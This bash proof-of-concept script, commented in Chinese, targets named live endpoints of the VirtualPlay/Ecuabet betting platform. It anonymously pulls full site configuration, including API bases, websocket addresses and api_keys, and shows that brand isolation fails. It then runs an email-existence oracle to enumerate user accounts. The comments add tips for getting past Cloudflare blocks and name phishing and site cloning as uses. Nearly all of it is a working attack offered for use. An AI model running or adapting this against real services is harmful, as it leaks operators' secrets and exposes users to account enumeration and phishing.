#!/usr/bin/env bash
# VirtualSoft 白标 Lobby 网关匿名 get_config 全量配置读取 + 跨品牌同源比对 + 用户库共用 oracle
# 适用：publicapi.virtualplay.co（对外网关） / partnerapi.<brand>.com（品牌网关） 同一实现
set -u
ENGINE="${ENGINE:-https://publicapi.virtualplay.co}"
BRAND="${BRAND:-https://partnerapi.ecuabet.com}"
OUT="${OUT:-./vsoft_cfg}"
mkdir -p "$OUT"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
RID() { printf '%d' $(( (RANDOM*RANDOM) % 9000000000000 + 1000000000000 )); }   # 13 位数字

post() {  # post <url-path-host> <json-body> <outfile>
  local host="$1" body="$2" out="$3"
  curl -sS -o "$out" -w "HTTP=%{http_code} SIZE=%{size_download}\n" \
    -X POST "https://$host/Lobby/Api" \
    -H 'Content-Type: application/json' \
    -H 'Origin: https://ecuabet.com' -H 'Referer: https://ecuabet.com/' \
    -H "User-Agent: $UA" \
    --data "$body"
}

echo '=== 1) 对外网关匿名 get_config（核心判据：200 / 937929B / code=0） ==='
post "${ENGINE#https://}" \
  "{\"command\":\"get_config\",\"params\":{},\"rid\":\"$(RID)\",\"wid\":\"\"}" "$OUT/engine_getconfig.json"
sha256sum "$OUT/engine_getconfig.json"

echo '=== 2) 品牌网关同命令（对照是否逐字节同源） ==='
post "${BRAND#https://}" \
  "{\"command\":\"get_config\",\"params\":{},\"rid\":\"$(RID)\",\"wid\":\"\"}" "$OUT/brand_getconfig.json"
sha256sum "$OUT/brand_getconfig.json"
if cmp -s "$OUT/engine_getconfig.json" "$OUT/brand_getconfig.json"; then
  echo '[!] IDENTICAL —— 品牌主机回吐的是同一份配置，品牌隔离失效'
else
  echo '[=] DIFF —— 该品牌配置不同（仍可能匿名泄露，逐字段比对）'
fi

echo '=== 3) 配置面关键字段（判真：partner/walletcode/urlApi/cmsApi/geoApi/ws） ==='
python3 - "$OUT/engine_getconfig.json" <<'PY'
import json,sys,re
d=json.load(open(sys.argv[1],encoding='utf-8'))['data']
for k in ('partner','walletcode','urlApi','urlVirtualplay','cmsApi','geoApi','recaptcha','ws','wsPie'):
    v=d.get(k)
    if isinstance(v,str) and 'api_key=' in v:      # 凭据脱敏
        v=re.sub(r'api_key=[^&]+','api_key=<REDACTED>',v)
    print(f'{k:16s}= {str(v)[:110]}')
print('data keys =',len(d),' | 版本 =',d.get('version'),d.get('versionBetShop'))
PY

echo '=== 4) 用户库共用 oracle（exists_email + params.site_id，必须带 site_id，否则 100001 Inusual Detected） ==='
echo -n '[已注册] '
post "${ENGINE#https://}" \
  "{\"command\":\"exists_email\",\"params\":{\"email\":\"<已知属于该品牌主库的邮箱>\",\"site_id\":\"8\"},\"rid\":\"$(RID)\",\"wid\":\"\"}" "$OUT/exists_yes.json"
cat "$OUT/exists_yes.json"; echo
sleep 3
echo -n '[未注册] '
post "${ENGINE#https://}" \
  "{\"command\":\"exists_email\",\"params\":{\"email\":\"no_such_9911@example.invalid\",\"site_id\":\"8\"},\"rid\":\"$(RID)\",\"wid\":\"\"}" "$OUT/exists_no.json"
cat "$OUT/exists_no.json"; echo

echo '=== 5) 非兜底旁证（真实业务目录，证明 200 不是错误页） ==='
for cmd in get_countries get_points; do
  echo -n "[$cmd] "
  post "${ENGINE#https://}" "{\"command\":\"$cmd\",\"params\":{},\"rid\":\"$(RID)\",\"wid\":\"\"}" "$OUT/$cmd.json"
  head -c 120 "$OUT/$cmd.json"; echo
  sleep 3
done

# ---------------------------------------------------------------------------
# 判据表（HTTP 恒 200，看体积/业务码）
#   get_config      : 200 + 937929B + {"code":0,...} + data 101 键        -> 匿名全量配置泄露
#                   : 200 但几百字节 / HTML                                -> 命中错误页或别的品牌
#   exists_email    : {"code":12,"msg":"El email ya esta registrado. ","error_code":19001} -> 已注册
#                   : {"code":0,"data":[]}                                 -> 未注册
#                   : {"code":12,"msg":"Inusual Detected. ","error_code":100001} -> 少 site_id
#   get_countries   : 200 / ~447644B 真实国家目录                          -> 证明业务真响应
#   get_points      : 200 / ~43818B 秘鲁网点目录                           -> 证明业务真响应
#
# 失败常见原因
#   1) 403 "error code: 1009"（17B）: Cloudflare 按出口地区/指纹拦。走平台记录代理可 200；纯直连常被拦。
#   2) 405/404: 路径必须是 /partner_api/Lobby/Api（对外网关）或 /Lobby/Api（品牌网关），
#      命令是 POST + JSON body，不是 query string。
#   3) rid 必须是 13 位数字；空串/非数字在老版本网关上直接业务错。
#   4) 全部回 Inusual Detected(100001): 命令缺必填 params（exists_email 要 site_id）。
#   5) 低频串行（>=3s/发），连续打会触发 CF 挑战。
#
# 影响面
#   - 匿名获取目标品牌完整前台配置：walletcode、urlApi/cmsApi/geoApi 基址、websocket 地址与 api_key、
#     recaptcha 开关、菜单/表单全部文案（可用于仿站、钓鱼、以及定位后续攻击面）。
#     （对外网关返回的是 partner=0 / walletcode=190582 的 Doradobet 配置，非请求方品牌 —— 品牌间配置串用）
#   - exists_email 可跨品牌做账号存在性枚举；与品牌主库同库 => 用户库隔离同样失效。
# ---------------------------------------------------------------------------